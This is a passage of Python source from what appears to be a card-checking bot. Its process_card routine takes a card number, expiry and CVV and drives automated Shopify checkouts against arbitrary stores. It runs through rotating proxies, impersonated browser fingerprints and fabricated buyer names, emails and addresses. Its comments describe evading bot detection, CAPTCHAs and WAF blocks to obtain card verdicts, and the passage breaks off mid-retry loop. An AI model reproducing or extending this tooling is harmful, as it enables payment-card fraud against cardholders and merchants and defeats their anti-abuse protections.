                out["gateway"] = (best.get("extensibilityDisplayName") or best.get("name"))
        pl = pay.get("paymentLines") or []
        if pl and isinstance(pl[0], dict):
            out["payment_stable_id"] = pl[0].get("stableId")
            out["payment_due_at"] = pl[0].get("dueAt")
            out["payment_special"] = pl[0].get("specialInstructions")
        pft = pay.get("paymentFlexibilityPaymentTermsTemplate")
        if isinstance(pft, dict) and pft.get("id"):
            out["flexibility_terms"] = pft
    except Exception: pass
    return out


# ═══════════════════════════════════════════════════════════════════════
# Main flow
# ═══════════════════════════════════════════════════════════════════════
async def process_card(cc, mes, ano, cvv, site_url, variant_id=None, proxy_str=None, force_country=None, exclude_vids=None):
    gateway = "UNKNOWN"
    currency = "USD"
    variant_price_fallback = "0.00"
    t0 = time.time()

    origin, url_variant, url_product_handle = normalize_and_extract(site_url)
    if not origin:
        return False, "Invalid site URL", gateway, variant_price_fallback, currency
    if not variant_id and url_variant:
        variant_id = url_variant
        print(f"[site] 🎯 variant_id extracted from URL: {variant_id}")

    ourl = origin
    proxy = parse_proxy(proxy_str) if proxy_str else None
    tag = f"[{cc[:6]}|{mes}|{ano}]"

    try:
        profile = random.choice(BROWSER_PROFILES)
        imp = profile["impersonate"]; ua = profile["ua"]
        print(f"{tag} profile={imp}")

        async with AsyncSession(impersonate=imp, timeout=SESSION_TIMEOUT, verify=False) as session:
            warm_headers = build_headers(profile, ourl, for_document=True)
            xhr_headers = build_headers(profile, ourl, for_document=False)
            primary = await fetch_primary_domain(session, ourl, xhr_headers, proxy)
            if primary and primary != ourl.rstrip("/"):
                print(f"{tag} 🔀 primary domain {ourl} → {primary}")
                ourl = primary
                warm_headers = build_headers(profile, ourl, for_document=True)
                xhr_headers = build_headers(profile, ourl, for_document=False)

            # Store's OWN country (from /meta.json) — we force THIS, not US.
            store_country, store_ships = await fetch_store_country(session, ourl, proxy, profile)
            if store_country:
                print(f"{tag} 🏠 store country={store_country} ships_to={len(store_ships)}")

            # Warmup. A DEAD proxy (connect refused / cannot connect /
            # resolve / timeout) must fail FAST — retrying a dead proxy
            # wastes ~45s per card. Only retry on transient blips. On any
            # hard connection error we return "Change Proxy" immediately
            # so /sh shows it instead of hanging.
            _warm_ok = False
            _dead_proxy = False
            _HARD_FAIL = ("could not connect", "connection refused",
                          "failed to connect", "could not resolve",
                          "resolver", "connect timeout", "timed out",
                          "operation timed out", "connection reset",
                          "proxy connect", "cannot connect", "ssl",
                          "err_proxy")
            for _wtry in range(2):
                try:
                    await session.get(ourl, headers=warm_headers, proxy=proxy,
                                      timeout=8, allow_redirects=True)
                    print(f"[warmup] ✅ {time.time()-t0:.2f}s root primed")
                    _warm_ok = True
                    break
                except Exception as e:
                    _elow = str(e).lower()
                    print(f"[warmup] ⚠️ try{_wtry+1} {_elow[:80]}")
                    if any(k in _elow for k in _HARD_FAIL):
                        _dead_proxy = True
                        break
                    if _wtry < 1:
                        await asyncio.sleep(0.5)
            if not _warm_ok:
                print(f"[warmup] ❌ proxy dead/unreachable — fail fast")
                return False, "Change Proxy", gateway, variant_price_fallback, currency

            # No NOT_SHOPIFY validation — proceed straight into the Shopify
            # checkout payload flow for every site (non-Shopify simply fails
            # naturally downstream).
            print(f"[verify] ➜ payload flow (no Shopify pre-check)")

            if variant_id:
                res = await asyncio.gather(detect_store_currency(session, ourl, proxy, profile),
                                           return_exceptions=True)
                if isinstance(res[0], str) and res[0]: currency = res[0]
                candidate = None
                print(f"[detect] ✅ {time.time()-t0:.2f}s currency={currency} candidate=provided")
            else:
                # Currency detect + cheapest fetch. Prefer the fast Storefront
                # GraphQL sortKey approach; fall back to products.json scan.
                res = await asyncio.gather(
                    detect_store_currency(session, ourl, proxy, profile),
                    return_exceptions=True)
                if isinstance(res[0], str) and res[0]: currency = res[0]
                candidate = None
                try:
                    candidate = await fetch_cheapest_via_sortkey(ourl, proxy=proxy, exclude_vids=exclude_vids)
                    if candidate:
                        print(f"[detect] ✅ sortkey cheapest {candidate['variant_id']} @ {candidate['price']}")
                except Exception as _ske:
                    print(f"[detect] sortkey failed: {str(_ske)[:80]}")
                if not candidate:
                    try:
                        _c = await fetch_cheapest_candidate(session, ourl, profile, proxy, exclude_vids=exclude_vids)
                        candidate = _c if not isinstance(_c, Exception) else None
                    except Exception:
                        candidate = None
                # 🔥 FALLBACK: if the custom primary domain returned nothing
                # (dead/wrong/404 domain), retry the candidate fetch on the
                # ORIGINAL .myshopify.com origin — it always works if the
                # store exists. Prevents false "No Purchasable Products!"
                # (e.g. c66f4f-a3.myshopify.com → dead custom domain).
                if not candidate and origin and ourl.rstrip("/") != origin.rstrip("/"):
                    print(f"[detect] ♻️ retry candidates on original origin {origin}")
                    try:
                        candidate = await fetch_cheapest_via_sortkey(origin, proxy=proxy)
                    except Exception:
                        candidate = None
                    if not candidate:
                        try:
                            _c = await fetch_cheapest_candidate(session, origin, profile, proxy)
                            candidate = _c if not isinstance(_c, Exception) else None
                        except Exception:
                            candidate = None
                    if candidate:
                        ourl = origin  # continue the flow on the working origin
                        warm_headers = build_headers(profile, ourl, for_document=True)
                        xhr_headers = build_headers(profile, ourl, for_document=False)
                        print(f"[detect] ✅ recovered on origin, candidate={candidate.get('variant_id')}")
                print(f"[detect] ✅ {time.time()-t0:.2f}s currency={currency} candidate={'yes' if candidate else 'no'}")

            if not candidate and not variant_id:
                return False, "<b>No Purchasable Products!</b>", gateway, "0.00", currency

            browse_referer = f"{ourl}/"

            product_handle = candidate.get("handle", "") if candidate else (url_product_handle or "")

            if variant_id:
                numeric_vid = str(variant_id).split("/")[-1]
                print(f"[candidate] using provided variant={numeric_vid}")
            else:
                numeric_vid = candidate["variant_id"]
                variant_price_fallback = candidate["price"]
                print(f"[candidate] cheapest variant={numeric_vid} price={candidate['price']}")

            add_referer = f"{ourl}/products/{product_handle}" if product_handle else f"{ourl}/"
            ok, payload = await storefront_cart_add(
                session, ourl, numeric_vid, 1, add_referer, proxy, profile)
            # Product-specific cart rejections (sold out / selling-plan-only /
            # min-order / can-only-be-purchased) mean THIS variant is bad, not
            # a card verdict. Re-pick a different variant and retry once.
            if (not ok) and isinstance(payload, str) and payload.startswith("Cart:"):
                _pl = payload.lower()
                # Any cart-add rejection is a bad variant (not a card verdict):
                # re-pick a different variant regardless of the exact wording.
                if True:
                    _bad = {str(numeric_vid)}
                    # "Cannot find variant" = sortkey(GraphQL) id not valid for
                    # cart/add.js (multi-market store). Prefer products.json
                    # (cart-valid ids) in that case.
                    _prefer_products_json = "cannot find variant" in _pl
                    for _try in range(3):
                        print(f"[cart] ♻️ bad variant {numeric_vid} ({payload[:40]}) — re-picking")
                        _alt = None
                        if _prefer_products_json:
                            try:
                                _alt = await fetch_cheapest_candidate(
                                    session, ourl, profile, proxy, exclude_vids=_bad)
                            except Exception:
                                _alt = None
                        if not _alt:
                            try:
                                _alt = await fetch_cheapest_via_sortkey(
                                    ourl, proxy=proxy, exclude_vids=_bad)
                            except Exception:
                                _alt = None
                        if not _alt:
                            try:
                                _alt = await fetch_cheapest_candidate(
                                    session, ourl, profile, proxy, exclude_vids=_bad)
                            except Exception:
                                _alt = None
                        if not _alt:
                            break
                        numeric_vid = _alt["variant_id"]
                        variant_price_fallback = _alt["price"]
                        product_handle = _alt.get("handle", product_handle)
                        add_referer = (f"{ourl}/products/{product_handle}"
                                       if product_handle else f"{ourl}/")
                        ok, payload = await storefront_cart_add(
                            session, ourl, numeric_vid, 1, add_referer, proxy, profile)
                        if ok:
                            print(f"[cart] ✅ alternative variant {numeric_vid} added")
                            break
                        _bad.add(str(numeric_vid))
            if not ok:
                return False, payload, gateway, variant_price_fallback, currency
            variant_id = payload["variant_id"]
            variant_price_fallback = payload["price"]
            # Record which variant we're using so the caller can exclude it
            # and pick the next-cheapest if this one can't be checked out.
            try:
                if isinstance(exclude_vids, set):
                    exclude_vids.add(str(variant_id))
                    exclude_vids.add(str(numeric_vid))
            except Exception:
                pass
            cart_requires_shipping = payload.get("requires_shipping", True)
            # ✅ REMOVED fake cookies. Relying on curl_cffi TLS + real flow.
            print(f"[cart] ✅ {time.time()-t0:.2f}s variant={variant_id} "
                  f"price={variant_price_fallback} ship_req={cart_requires_shipping}")

            cart_html = await view_cart_page(session, ourl, add_referer, proxy, profile)

            _ck_country = store_country or "US" if force_country not in ("LOCALE",) else None
            checkout_url, text, response = await resolve_checkout_after_cart(
                session, ourl, cart_html, proxy, profile, country=_ck_country)
            # Checkout page can be WAF-challenged transiently on datacenter
            # proxies — retry the resolve up to 2 more times before declaring
            # Change Proxy (real block).
            _crtry = 0
            while (not checkout_url or not response or is_waf_block(text or "")) and _crtry < 2:
                _crtry += 1
                print(f"[checkout] ♻️ WAF/empty — re-resolving ({_crtry}/2)")
                await asyncio.sleep(1.0 + _crtry)
                try:
                    checkout_url, text, response = await resolve_checkout_after_cart(
                        session, ourl, cart_html, proxy, profile, country=_ck_country)
                except Exception as _ce:
                    print(f"[checkout] re-resolve exc {str(_ce)[:80]}")
            if checkout_url == "AUTH_REQUIRED":
                return False, "Site requires login!", gateway, variant_price_fallback, currency
            if not checkout_url or not response:
                if is_waf_block(text or ""):
                    return False, "Change Proxy", gateway, variant_price_fallback, currency
                return False, "Failed to get checkout URL", gateway, variant_price_fallback, currency
            
            checkout_origin = urlparse(checkout_url).netloc
            if checkout_origin != urlparse(ourl).netloc:
                print(f"[checkout] ↪️ domain shift {urlparse(ourl).netloc} → {checkout_origin}")

            await asyncio.sleep(0.5)

            # 🔥 FIX: Proactively discover fresh persisted IDs before first API
            # call. Stale hardcoded IDs cause a PersistedQueryNotFound round-trip
            # which adds an extra request that Shopify's bot detection flags.
            atm = re.search(r"/checkouts/cn/([^/?]+)", checkout_url)
            source_id = atm.group(1) if atm else str(uuid.uuid4()).replace("-", "").upper()
            attempt_token = _gen_attempt_token(source_id)
            page_id = _gen_page_id()
            gql_referer = _payment_referer(checkout_url, source_id)
            print(f"[checkout] referer={gql_referer[:120]}")

            sst = (response.headers.get("X-Checkout-One-Session-Token")
                   or response.headers.get("x-checkout-one-session-token"))
            if not sst:
                for pat, ep in (
                    # SingleFile saves unquoted attrs with single-quote wrapped JSON: name=X content='"VAL"'
                    ("name=serialized-sessionToken content='\"", "\"'"),
                    ('name="serialized-sessionToken" content=\'\"', '\"\''),
                    ('name="serialized-sessionToken" content="&quot;', "&quot;"),
                    ('name="serialized-sessionToken" content="', '"'),
                    ('"serializedSessionToken":"', '"'),
                    ('data-session-token="', '"'),
                    ('"sessionToken":"', '"'),
                ):
                    sst = extract_between(text, pat, ep)
                    if sst:
                        sst = sst.replace("&quot;", "").strip('"').strip("'")
                        break
            # 🔥 FIX: Extract the session identifier for bot validation
            session_identifier = None
            for pat, ep in (
                ("name=serialized-checkoutSessionIdentifier content='\"", "\"'"),
                ('name="serialized-checkoutSessionIdentifier" content=\'\"', '\"\''),
                ('name="serialized-checkoutSessionIdentifier" content="', '"'),
                ('name="serialized-checkoutSessionIdentifier" content="&quot;', '&quot;'),
            ):
                session_identifier = extract_between(text, pat, ep)
                if session_identifier:
                    session_identifier = session_identifier.replace("&quot;", "").strip('"').strip("'")
                    break
            if session_identifier:
                print(f"[checkout] ✅ session_identifier={session_identifier[:15]}...")
                
            # 🔥 FIX: Extract sourceToken and sourceType
            source_token = None
            for pat, ep in (
                ("name=serialized-sourceToken content='\"", "\"'"),
                ('name="serialized-sourceToken" content=\'\"', '\"\''),
                ('name="serialized-sourceToken" content="', '"'),
                ('name="serialized-sourceToken" content="&quot;', '&quot;'),
            ):
                source_token = extract_between(text, pat, ep)
                if source_token:
                    source_token = source_token.replace("&quot;", "").strip('"').strip("'")
                    break

            source_type = None
            for pat, ep in (
                ("name=serialized-sourceType content='\"", "\"'"),
                ('name="serialized-sourceType" content=\'\"', '\"\''),
                ('name="serialized-sourceType" content="', '"'),
                ('name="serialized-sourceType" content="&quot;', '&quot;'),
            ):
                source_type = extract_between(text, pat, ep)
                if source_type:
                    source_type = source_type.replace("&quot;", "").strip('"').strip("'")
                    break
            if not source_type:
                source_type = "cn"

            if "login" in checkout_url.lower():
                return False, "Site requires login!", gateway, variant_price_fallback, currency
            if not sst:
                # Surface WHY there's no token (proxy throttle vs a real page
                # issue) so it's debuggable, not a blind "Change Proxy".
                _low = (text or "").lower()
                if looks_like_block_or_throttle(text):
                    _why = "throttle/WAF"
                    if "too many" in _low or "rate" in _low: _why = "rate-limit"
                    elif "captcha" in _low: _why = "captcha"
                    return False, f"Change Proxy (no token: {_why})", gateway, variant_price_fallback, currency
                # Page loaded but token absent — report size + what we saw.
                _diag = "no-token-page"
                if "<html" not in _low and "<!doctype" not in _low:
                    _diag = "non-html/no-token"
                return False, f"Failed to get session token ({_diag}, len={len(text or '')})", gateway, variant_price_fallback, currency

            unesc = text.replace("&quot;", '"').replace("&amp;", "&").replace("&#39;", "'")
            
            queueToken = (extract_between(text, "queueToken&quot;:&quot;", "&quot;")
                          or extract_between(text, '"queueToken":"', '"'))
            
            # 🔥 FIX: Extract the real stableId from the serialized graphql blob
            stableId = None
            # try serialized-graphql first — handles both quoted and unquoted attrs (SingleFile)
            for sg_pat in (
                r'name="serialized-graphql" content="([^"]+)"',
                r"name=serialized-graphql content='([^']+)'",
                r'name=serialized-graphql content="([^"]+)"',
            ):
                m = re.search(sg_pat, text)
                if m:
                    try:
                        sg = m.group(1).replace('&quot;', '"').replace('&amp;', '&').replace('&#39;', "'")
                        mj = re.search(r'"merchandiseLines"\s*:\s*\[\s*\{[^{}]*"stableId"\s*:\s*"([^"]+)"', sg)
                        if mj: stableId = mj.group(1)
                        if not stableId:
                            mj = re.search(r'"stableId"\s*:\s*"([0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{12})"', sg)
                            if mj: stableId = mj.group(1)
                    except Exception:
                        pass
                    if stableId:
                        break
            if not stableId:
                m = re.search(r'"buyerProposal"[^{}]*"merchandiseLines"\s*:\s*\[\s*\{[^{}]*"stableId"\s*:\s*"([^"]+)"', unesc)
                if m: stableId = m.group(1)
            if not stableId:
                m = re.search(r'"merchandiseLines"\s*:\s*\[\s*\{[^{}]*"stableId"\s*:\s*"([^"]+)"', unesc)
                if m: stableId = m.group(1)
            if not stableId:
                m = re.search(r'"stableId"\s*:\s*"([0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{12})"', unesc)
                if m: stableId = m.group(1)
            
            if stableId:
                print(f"[checkout] ✅ stableId={stableId}")
            else:
                # Fallback: generate a random UUID if not found in HTML
                stableId = str(uuid.uuid4())
                print(f"[checkout] ⚠️ stableId not found, generated={stableId}")
            
            merch = (extract_between(text, "ProductVariantMerchandise/", "&quot;")
                     or extract_between(text, '"merchandiseId":"gid://shopify/ProductVariantMerchandise/', '"')
                     or str(variant_id))
            
            # Detect tax-inclusive markets (SG GST, UK/EU VAT). These require
            # a CONCRETE tax total at submit, not {any: true}, else Shopify
            # returns TAX_TAX_INCLUSIVITY_MISMATCH.
            taxes_included = bool(re.search(r'"taxesIncluded"\s*:\s*true', unesc))
            print(f"[tax] taxesIncluded={taxes_included}")

            # 🔥 FIX: Extract the real currency from the checkout HTML
            m = re.search(r'"presentmentCurrency"\s*:\s*"([A-Z]{3})"', unesc)
            if m:
                html_currency = m.group(1)
                if html_currency != currency:
                    print(f"[currency] 🔧 {currency} → {html_currency} (from checkout HTML)")
                    currency = html_currency
            else:
                m = re.search(r'"currencyCode"\s*:\s*"([A-Z]{3})"', unesc)
                if m:
                    html_currency = m.group(1)
                    if html_currency != currency:
                        print(f"[currency] 🔧 {currency} → {html_currency} (from checkout HTML)")
                        currency = html_currency

            # 🔥 FIX: Extract the AUTHORITATIVE buyer country from the checkout
            # HTML's buyerIdentity block. This is what Shopify validates the
            # submit against; guessing it from currency alone triggers
            # BUYER_IDENTITY_PRESENTMENT_CURRENCY_DOES_NOT_MATCH.
            html_country = None
            _bi = re.search(
                r'"presentmentCurrency"\s*:\s*"([A-Z]{3})"\s*,\s*"countryCode"\s*:\s*"([A-Z]{2})"',
                unesc)
            if _bi:
                html_currency, html_country = _bi.group(1), _bi.group(2)
                print(f"[buyerIdentity] ✅ presentment={html_currency} country={html_country} (from HTML)")
            else:
                _bi2 = re.search(r'"countryCode"\s*:\s*"([A-Z]{2})"\s*,\s*"market"', unesc)
                if _bi2:
                    html_country = _bi2.group(1)

            # ── FORCE THE STORE'S OWN COUNTRY ──
            # Use the store's home country (from /meta.json) for the delivery
            # address + presentment currency. This guarantees the store ships
            # there and prices/tax match its configured market — no intl
            # surcharge, no "won't ship" UnavailableTerms.
            _store_forced = False
            if force_country is None and store_country:
                _sc = store_country
                if _sc == "US":
                    addr = _gen_us_addr()
                elif _sc in book:
                    _e = random.choice(book[_sc]).copy()
                    _e["countryCode"] = _sc
                    addr = _e
                else:
                    addr = None
                if addr is not None:
                    _tccy = _currency_for_country(_sc) or currency
                    if _tccy and _tccy != currency:
                        print(f"[address] 🏠 store country {_sc}: presentment {currency} → {_tccy}")
                        currency = _tccy
                    country_code = addr["countryCode"]
                    _store_forced = True
                    print(f"[address] 🏠 forced store country {_sc} ({country_code})")
            if force_country == "LOCALE" and html_country and html_country in book:
                _e = random.choice(book[html_country]).copy()
                _e["countryCode"] = html_country
                addr = _e
                currency = _currency_for_country(html_country) or currency
                print(f"[address] 🏠 locale fallback -> {html_country} ({currency})")
                _store_forced = True

            # Address country must follow the FINAL presentment currency
            # (the checkout HTML is authoritative; cart.js can be a stale
            # geo-session artifact like INR-vs-USD). Mismatch here triggers
            # BUYER_IDENTITY_PRESENTMENT_CURRENCY_DOES_NOT_MATCH.
            addr = pick_addr(currency) if not _store_forced else addr
            # Map the checkout URL locale (/en-xx/) to a matching address
            # country. en-ca -> Canada, en-gb -> Germany (per config), etc.
            # This aligns the delivery country with the market Shopify opened
            # for that locale, so shipping/currency fit and we avoid the
            # high-international-shipping CAPTCHA.
            _LOCALE_COUNTRY = {
                "ca": "CA", "us": "US", "gb": "DE", "de": "DE",
                "au": "AU", "nz": "NZ", "sg": "SG", "ie": "IE",
                "fr": "FR", "es": "ES", "it": "IT", "nl": "NL",
                "ch": "CH", "jp": "JP", "kr": "KR", "hk": "HK",
                "mx": "MX", "br": "BR", "in": "IN", "th": "TH", "cn": "CN",
            }
            _loc = None
            _lm = re.search(r"/en-([a-z]{2})(?:/|\?|$)", checkout_url or "")
            if _lm:
                _loc = _lm.group(1)
            # currency each target country uses (so we can keep presentment in
            # sync and avoid BUYER_IDENTITY_PRESENTMENT_CURRENCY_DOES_NOT_MATCH)
            _COUNTRY_CCY = {
                "US": "USD", "CA": "CAD", "DE": "EUR", "IE": "EUR",
                "FR": "EUR", "ES": "EUR", "IT": "EUR", "NL": "EUR",
                "CH": "CHF", "GB": "GBP", "AU": "AUD", "NZ": "NZD",
                "SG": "SGD", "JP": "JPY", "KR": "KRW", "HK": "HKD",
                "MX": "MXN", "BR": "BRL", "IN": "INR", "TH": "THB", "CN": "CNY",
            }
            if (not _store_forced) and force_country is None and _loc and _loc in _LOCALE_COUNTRY:
                _lc = _LOCALE_COUNTRY[_loc]
                if _lc == "US":
                    addr = _gen_us_addr()
                elif _lc in book:
                    _e = random.choice(book[_lc]).copy()
                    _e["countryCode"] = _lc
                    addr = _e
                # Keep presentment currency in sync with the target country so
                # the currency/country pair never mismatches.
                _tccy = _COUNTRY_CCY.get(_lc)
                if _tccy and _tccy != currency:
                    print(f"[address] 🗺 locale en-{_loc} -> {_lc} · currency {currency} → {_tccy}")
                    currency = _tccy
                else:
                    print(f"[address] 🗺 locale en-{_loc} -> {_lc}")
            if force_country == "US":
                # A forced US retry MUST also flip the presentment currency to
                # USD — a US billing/delivery country with a non-USD presentment
                # currency is exactly what fails with
                # BUYER_IDENTITY_PRESENTMENT_CURRENCY_DOES_NOT_MATCH.
                addr = _gen_us_addr()
                if currency != "USD":
                    print(f"[address] 🔁 forced US retry — presentment {currency} → USD")
                    currency = "USD"
                print(f"[address] 🔁 forced US retry (delivery zone)")
            elif (not _store_forced) and html_country and force_country is None and not (_loc and _loc in _LOCALE_COUNTRY):
                # PREFER US for USD-presentment: most stores ship to the US for
                # $0/cheap (a high intl shipping total like SG $21 triggers
                # Shopify's amount-based CAPTCHA -> false CARD_DECLINED). A US
                # address keeps the total minimal AND avoids the captcha, which
                # is exactly how Rukia gets a clean card verdict.
                if (currency or "").upper() == "USD":
                    addr = _gen_us_addr()
                    print(f"[address] 🎯 picked US (free-ship, USD presentment)")
                elif html_country in book:
                    # Non-USD presentment: keep country ⟷ currency in sync to
                    # avoid BUYER_IDENTITY_PRESENTMENT_CURRENCY_DOES_NOT_MATCH.
                    e = random.choice(book[html_country]).copy()
                    e["countryCode"] = html_country
                    addr = e
                    print(f"[address] 🎯 picked {html_country} (from buyerIdentity)")
            country_code = addr["countryCode"]

            firstName, lastName = Utils.get_random_name()
            email = Utils.generate_email(firstName, lastName)
            phone = addr["phone"]; street = addr["address1"]
            city = addr["city"]; state = addr["zoneCode"]; s_zip = addr["postalCode"]
            address2 = ""
            billing_street = _billing_street_dict(street, address2, city, country_code,
                                                  s_zip, firstName, lastName, state, phone)

            build_id = None
            bm = re.search(r'"commitSha"\s*:\s*"([a-f0-9]{40})"', unesc)
            if bm: build_id = bm.group(1)

            pci_build = PCI_BUILD_ID
            bm_pci = re.search(r'checkout\.pci\.shopifyinc\.com/build/([a-f0-9]{7,8})/', unesc)
            if bm_pci: pci_build = bm_pci.group(1)

            transformer_fp_v2 = None
            tfp = re.search(r'"transformerFingerprintV2"\s*:\s*"([^"]+)"', unesc)
            if not tfp:
                tfp = re.search(r'transformerFingerprintV2&quot;:&quot;([^&]+)&quot;', text)
            if tfp: transformer_fp_v2 = tfp.group(1)

            ident_sig = None
            for sp in (
                r'checkoutCardsinkCallerIdentificationSignature":"([^"]+)"',
                r'"identificationSignature"\s*:\s*"([^"]+)"',
                r'"callerIdentificationSignature"\s*:\s*"([^"]+)"',
                r'"identification_signature"\s*:\s*"([^"]+)"',
                r'checkoutCardsinkCallerIdentificationSignature&quot;:&quot;([^&]+)&quot;',
                r'identificationSignature&quot;:&quot;([^&]+)&quot;',
            ):
                im = re.search(sp, unesc) or re.search(sp, text)
                if im:
                    ident_sig = im.group(1).replace("&quot;", "").strip('"').strip("'")
                    break

            script_sig = None; script_sig_uuid = None
            mm = re.search(r'"signature"\s*:\s*"([^"]+)"', unesc) or \
                 re.search(r'signature&quot;:&quot;([^&]+)&quot;', text)
            if mm: script_sig = mm.group(1).replace("&quot;", "").strip('"')
            mm = re.search(r'"signatureUuid"\s*:\s*"([^"]+)"', unesc) or \
                 re.search(r'signatureUuid&quot;:&quot;([^&]+)&quot;', text)
            if mm: script_sig_uuid = mm.group(1).replace("&quot;", "").strip('"')

            payment_scope = checkout_origin
            for sp in (r'"paymentSessionScope":"([^"]+)"',
                       r'paymentSessionScope&quot;:&quot;([^&]+)&quot;',
                       r'"payment_session_scope":"([^"]+)"'):
                m = re.search(sp, unesc) or re.search(sp, text)
                if m: payment_scope = m.group(1); break

            print(f"[checkout] ✅ {time.time()-t0:.2f}s build_id={'OK' if build_id else 'MISS'} "
                  f"pci_build={pci_build} tfp={'OK' if transformer_fp_v2 else 'MISS'} "
                  f"sig={'OK' if script_sig else 'MISS'} ident={'OK' if ident_sig else 'MISS'}")

            headers = _gql_headers(profile, checkout_origin, source_id, sst,
                                   gql_referer, build_id=build_id, ident_sig=ident_sig,
                                   session_identifier=session_identifier,
                                   source_token=source_token, source_type=source_type)

            # 🔥 FIX: Proactively discover fresh persisted IDs before first API
            # call. Stale hardcoded IDs trigger an extra PersistedQueryNotFound
            # round-trip that Shopify bot detection flags.
            fresh_ids = await get_ids_for_build(
                build_id, session, text, checkout_origin,
                headers, proxy, profile)
            if fresh_ids:
                for op in ("Proposal", "SubmitForCompletion", "PollForReceipt"):
                    if fresh_ids.get(op):
                        _set_persisted_id(op, fresh_ids[op])
                        print(f"[persisted] fresh {op} ({fresh_ids[op][:12]}…)")
            else:
                print(f"[persisted] no fresh IDs; using hardcoded")

            negotiated_stable_id = stableId or ""
            delivery_strategy = ""
            no_delivery_mode = not cart_requires_shipping
            checkpoint_data = None
            _invalid_var_retried = False
            _zone_retried = False

            # 🔥 FIX: delivery address needs to be a partialStreetAddress, not "any"
            initial_delivery = {
                "deliveryLines": [{
                    "destination": {"partialStreetAddress": {
                        "address1": street, "address2": address2, "city": city,
                        "countryCode": country_code, "postalCode": s_zip,
                        "firstName": firstName, "lastName": lastName, "zoneCode": state, "phone": phone}},
                    "selectedDeliveryStrategy": {
                        "deliveryStrategyMatchingConditions": {
                            "estimatedTimeInTransit": {"any": True}, 
                            "shipments": {"any": True}
                        }, 
                        "options": {}
                    },
                    "targetMerchandiseLines": {"any": True},
                    "deliveryMethodTypes": ["NONE"] if no_delivery_mode else ["SHIPPING"],
                    "expectedTotalPrice": {"any": True}, 
                    "destinationChanged": True
                }],
                "noDeliveryRequired": [], 
                "useProgressiveRates": True,
                "prefetchShippingRatesStrategy": None, 
                "supportsSplitShipping": True,
            }
            if no_delivery_mode:
                # Digital-only cart: a NONE delivery line must not carry a
                # shipping address or a SHIPPING strategy.
                initial_delivery["deliveryLines"] = [_delivery_none_line(None)]

            # ── Proposal variables
            # 🔥 FIX: For P1, do not send stableId, let Shopify figure it out.
            # Also send the exact merch GID.
            proposal_variables = {
                "sessionInput": {"sessionToken": sst},
                "queueToken": queueToken or "",
                "changesetTokens": [],
                "discounts": {"lines": [], "acceptUnexpectedDiscounts": True},
                "delivery": initial_delivery,
                "deliveryExpectations": {"deliveryExpectationLines": []},
                "merchandise": {"merchandiseLines": [{
                    "stableId": stableId, 
                    "merchandise": {"productVariantReference": {
                        "id": f"gid://shopify/ProductVariantMerchandise/{merch}",
                        "variantId": f"gid://shopify/ProductVariant/{variant_id}",
                        "properties": [], "sellingPlanId": None, "sellingPlanDigest": None}},
                    "quantity": {"items": {"value": 1}},
                    "expectedTotalPrice": {"any": True},
                    "lineComponentsSource": None, "lineComponents": []}]},
                "payment": {
                    "totalAmount": {"any": True}, "paymentLines": [],
                    "billingAddress": {"streetAddress": dict(billing_street)},
                    "creditCardBin": _cc_bin(cc),
                    "allowStoreCredit": False,
                },
                "buyerIdentity": {
                    "customer": {"presentmentCurrency": currency, "countryCode": country_code},
                    "email": email, "emailChanged": False,
                    "phoneCountryCode": country_code,
                    "phone": phone,
                    "marketingConsent": [{"email": {"consentState": "DECLINED", "value": email}}],
                    "messagingMarketingConsent": {
                        "consentState": "DECLINED",
                        "countryCode": country_code,
                        "disclosureCountryCode": country_code,
                    },
                    "shopPayOptInPhone": {"countryCode": country_code},
                    "rememberMe": False},
                "tip": {"tipLines": []},
                "taxes": {"proposedAllocations": None,
                          "proposedTotalAmount": {"any": True},
                          "proposedTotalIncludedAmount": None,
                          "proposedMixedStateTotalAmount": None,
                          "proposedExemptions": []},
                "note": {"message": None, "customAttributes": []},
                "localizationExtension": {"fields": []},
                "nonNegotiableTerms": None,
                "scriptFingerprint": {"signature": script_sig,
                                      "signatureUuid": script_sig_uuid,
                                      "lineItemScriptChanges": [],
                                      "paymentScriptChanges": [],
                                      "shippingScriptChanges": []},
                "optionalDuties": {"buyerRefusesDuties": False},
            }
            if transformer_fp_v2:
                proposal_variables["transformerFingerprintV2"] = transformer_fp_v2

            proposal_payload = {"variables": proposal_variables,
                                "operationName": "Proposal"}

            response, resp_text = await gql(
                session, "Proposal", headers, proposal_payload, proxy,
                checkout_html=text, checkout_origin=checkout_origin,
                build_id=build_id, profile=profile)

            if resp_text == "Change Proxy":
                return False, "Change Proxy", gateway, variant_price_fallback, currency
            _log_aux_signals("P1", resp_text)
            if is_waf_block(resp_text):
                return False, "Change Proxy (WAF on P1)", gateway, variant_price_fallback, currency
            if is_captcha_required(resp_text):
                real_err = extract_real_error_from_text(resp_text)
                return False, f"CAPTCHA: {real_err or 'REQUIRED'}", gateway, variant_price_fallback, currency

            try:
                resp_json = json.loads(resp_text)
            except json.JSONDecodeError:
                if _looks_like_connection_error(resp_text) or looks_like_block_or_throttle(resp_text):
                    return False, "Change Proxy", gateway, variant_price_fallback, currency
                return False, "Failed to parse proposal response", gateway, variant_price_fallback, currency
            if "errors" in resp_json:
                return False, f"GraphQL Error: {resp_json['errors'][0].get('message', 'unknown')}", \
                       gateway, variant_price_fallback, currency

            result = (resp_json.get("data", {}).get("session", {})
                      .get("negotiate", {}).get("result", {})) or {}
            rtype = result.get("__typename", "")
            if rtype == "CheckpointDenied":
                return False, "Checkpoint Denied", gateway, variant_price_fallback, currency
            if rtype == "Throttled":
                # Shopify's Throttled result carries a pollAfter hint — it
                # means "wait then re-ask", not a hard failure. Retry the P1
                # proposal a couple of times before giving up so single-proxy
                # bursts still complete.
                _thr_ok = False
                for _tt in range(3):
                    wait = _safe_poll_seconds(result.get("pollAfter"))
                    await asyncio.sleep(max(wait, 2.0) + _tt * 1.5)
                    response, resp_text = await gql(
                        session, "Proposal", headers, proposal_payload, proxy,
                        checkout_html=text, checkout_origin=checkout_origin,
                        build_id=build_id, profile=profile)
                    if resp_text == "Change Proxy":
                        return False, "Change Proxy", gateway, variant_price_fallback, currency
                    if is_waf_block(resp_text):
                        return False, "Change Proxy (WAF on P1-throttle)", gateway, variant_price_fallback, currency
                    try:
                        _tj = json.loads(resp_text)
                    except json.JSONDecodeError:
                        continue
                    if "errors" in _tj:
                        return False, f"GraphQL Error: {_tj['errors'][0].get('message','unknown')}", \
                               gateway, variant_price_fallback, currency
                    resp_json = _tj
                    result = (_tj.get("data", {}).get("session", {})
                              .get("negotiate", {}).get("result", {})) or {}
